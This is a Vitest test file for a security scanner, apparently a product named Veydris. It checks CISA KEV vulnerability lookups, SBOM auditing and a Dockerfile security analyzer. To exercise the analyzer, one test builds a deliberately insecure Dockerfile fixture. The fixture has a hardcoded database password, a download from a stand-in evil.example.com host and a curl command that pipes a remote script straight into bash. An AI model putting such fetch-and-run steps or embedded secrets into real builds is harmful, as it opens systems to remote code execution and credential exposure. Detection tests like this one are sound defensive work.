import { describe, it, expect, vi, afterEach } from "vitest";
import fs from "node:fs";
import path from "node:path";
import { lookupCisaKevOffline, refreshCisaKevCatalog } from "@/lib/scanner/cisaKevCatalog";
import { auditSupplyChain, auditWorkspaceDependencies } from "@/lib/scanner/sbomSupplyChainEngine";
import { analyzeDockerfileSecurity } from "@/lib/sonar/dockerfileAnalyzer";
import { CodeQualityAnalyzer } from "@/lib/sonar/codeQualityAnalyzer";

describe("CISA KEV Intelligence & CIS Dockerfile Security Analyzer", () => {
  afterEach(() => {
    vi.restoreAllMocks();
  });

  it("enriches SBOM CVEs with CISA KEV catalog and supports live KEV refresh with fallback", async () => {
    const kev = lookupCisaKevOffline("CVE-2023-44487");
    expect(kev).not.toBeNull();
    expect(kev?.cveID).toBe("CVE-2023-44487");

    const audit = await auditSupplyChain({
      ecosystem: "go",
      rawManifestText: "require golang.org/x/net v0.15.0\n",
      projectName: "kev-go-test",
    });
    const rapidReset = audit.vulnerabilities.find((v) => v.cveId === "CVE-2023-44487");
    expect(rapidReset?.cisaKev).toBe(true);
    expect(rapidReset?.kevDueDate).toBe("2023-10-31");

    vi.spyOn(globalThis, "fetch").mockResolvedValueOnce(
      new Response(
        JSON.stringify({
          vulnerabilities: [
            {
              cveID: "CVE-2099-0001",
              vendorProject: "Test",
              product: "Demo",
              vulnerabilityName: "Mock KEV",
              dateAdded: "2026-01-01",
              dueDate: "2026-01-15",
              knownRansomwareCampaignUse: "Unknown",
            },
          ],
        }),
        { status: 200 }
      )
    );
    const refreshed = await refreshCisaKevCatalog();
    expect(refreshed.loaded).toBe(true);
    expect(lookupCisaKevOffline("CVE-2099-0001")?.vulnerabilityName).toBe("Mock KEV");
  });

  it("detects CIS Docker Benchmark & CWE flaws in Dockerfiles via CodeQualityAnalyzer", () => {
    const insecureDockerfile = [
      "FROM node:latest",
      "ENV DATABASE_PASSWORD=super_secret_pw",
      "ADD https://evil.example.com/setup.sh /tmp/setup.sh",
      "RUN curl -sSL https://evil.example.com/install.sh | bash",
      "USER root",
      'CMD ["node", "server.js"]',
    ].join("\n");

    const directIssues = analyzeDockerfileSecurity(insecureDockerfile, "Dockerfile");
    const ruleIds = directIssues.map((i) => i.ruleId);
    expect(ruleIds).toContain("DOC-001");
    expect(ruleIds).toContain("DOC-002");
    expect(ruleIds).toContain("DOC-003");
    expect(ruleIds).toContain("DOC-004");
    expect(ruleIds).toContain("DOC-005");
    expect(ruleIds).toContain("DOC-006");

    const report = CodeQualityAnalyzer.analyzeCode(insecureDockerfile, "Dockerfile", "dockerfile");
    expect(report.qualityGate).toBe("FAILED");
    expect(report.issues.some((i) => i.ruleId === "DOC-003")).toBe(true);
  });

  it("dogfoods Veydris standards on Veydris own Dockerfile and workspace SBOM", async () => {
    const df = fs.readFileSync(path.join(process.cwd(), "Dockerfile"), "utf8");
    const docIssues = analyzeDockerfileSecurity(df, "Dockerfile");
    expect(docIssues).toEqual([]);

    const sbom = await auditWorkspaceDependencies(process.cwd(), false);
    expect(sbom.summary.owaspA06Status).toBe("NOT_ASSESSED");
    expect(sbom.summary.totalVulnerabilities).toBe(0);
  });
});
